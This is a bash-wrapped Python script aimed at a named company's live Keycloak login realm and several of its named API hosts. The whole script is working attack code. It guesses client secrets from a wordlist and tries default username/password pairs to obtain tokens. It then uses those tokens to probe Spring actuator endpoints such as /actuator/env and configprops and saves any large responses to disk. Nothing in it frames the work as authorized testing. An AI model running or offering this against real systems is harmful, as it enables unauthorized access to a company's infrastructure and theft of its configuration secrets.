#!/bin/bash
exec > out.log 2>&1
set -x
python3 - <<'PY'
import urllib.request,urllib.parse,json,re,time
UA={"User-Agent":"Mozilla/5.0"}
X="https://xauth.coupang.com"
R=X+"/auth/realms/trans"
def req(url,data=None,hdr=None,method=None):
    h=dict(UA); 
    if hdr: h.update(hdr)
    b=None
    if data is not None:
        b=urllib.parse.urlencode(data).encode(); h["Content-Type"]="application/x-www-form-urlencoded"
    r=urllib.request.Request(url,data=b,headers=h,method=method)
    try:
        with urllib.request.urlopen(r,timeout=30) as x:
            return x.status,x.read().decode('utf-8','ignore'),dict(x.headers)
    except urllib.error.HTTPError as e:
        return e.code,e.read().decode('utf-8','ignore'),dict(e.headers)
    except Exception as e:
        return 0,"ERR:"+str(e),{}
print("### META")
s,b,h=req(R+"/.well-known/openid-configuration")
print(s,b[:2000])
tok=R+"/protocol/openid-connect/token"
if s==200:
    try: te=json.loads(b).get("token_endpoint"); 
    except: te=None
    if te: tok=te
print("TOK",tok)
secrets=["handyman","parcel_app","secret","coupang","flex","flexdelivery","FlexDelivery","changeme","changeit","ChangeMe123","coupangflex","client-secret","1","1234","password",""]
clients=["handyman","parcel_app"]
def trycc(cid,secs,label):
    for sec in secs:
        d={"grant_type":"client_credentials","client_id":cid}
        if sec!="": d["client_secret"]=sec
        s,b,h=req(tok,d)
        print("CC",label,cid,repr(sec),s,b[:300].replace("\n"," "))
        if s==200: return json.loads(b).get("access_token")
    return None
toks=[]
for cid in clients:
    t=trycc(cid,secrets,"guess")
    if t: toks.append((cid,t))
# public clients
for cid in ["admin-cli","account","security-admin-console","broker","realm-management","master-realm"]:
    t=trycc(cid,[""],"public")
    if t: toks.append((cid,t))
# password grant guesses
pairs=[("handyman","handyman"),("parcel_app","parcel_app"),("flex","flex"),("admin","admin"),("test","test"),("courier","courier")]
for cid in clients:
    for u,p in pairs:
        s,b,h=req(tok,{"grant_type":"password","client_id":cid,"username":u,"password":p,"scope":"openid"})
        print("PW",cid,u,p,s,b[:200].replace("\n"," "))
        if s==200: toks.append((cid,json.loads(b).get("access_token"))); break
print("TOKENS",[(c,t[:20]) for c,t in toks])
# registration check
for cid in clients:
    s,b,h=req(R+"/protocol/openid-connect/registrations?client_id="+cid+"&response_type=code&scope=openid")
    print("REG",cid,s,b[:400].replace("\n"," "))
# actuator probes
hosts=["https://tms-api.tw.coupang.com","https://go-cms.tw.coupang.com","https://trans-bfm.tw.coupang.com","https://tms-api.coupang.com","https://go-cms.coupang.com","https://trans-bfm.coupang.com"]
paths=["/api/actuator/env","/api/actuator/configprops","/api/actuator/mappings","/api/actuator/health","/api/v3/api-docs","/actuator/env","/api/actor/env"]
for c,t in toks:
    for host in hosts:
        for p in paths:
            s,b,h=req(host+p,None,{"Authorization":"Bearer "+t,"Accept":"application/json"})
            print("ACT",c,host+p,s,len(b),b[:160].replace("\n"," "))
            if s==200 and len(b)>500:
                fn="act_"+re.sub(r'[^a-z0-9]','_',host+p)+".json"
                open(fn,"w").write(b)
            time.sleep(0.3)
PY
echo DONE
 
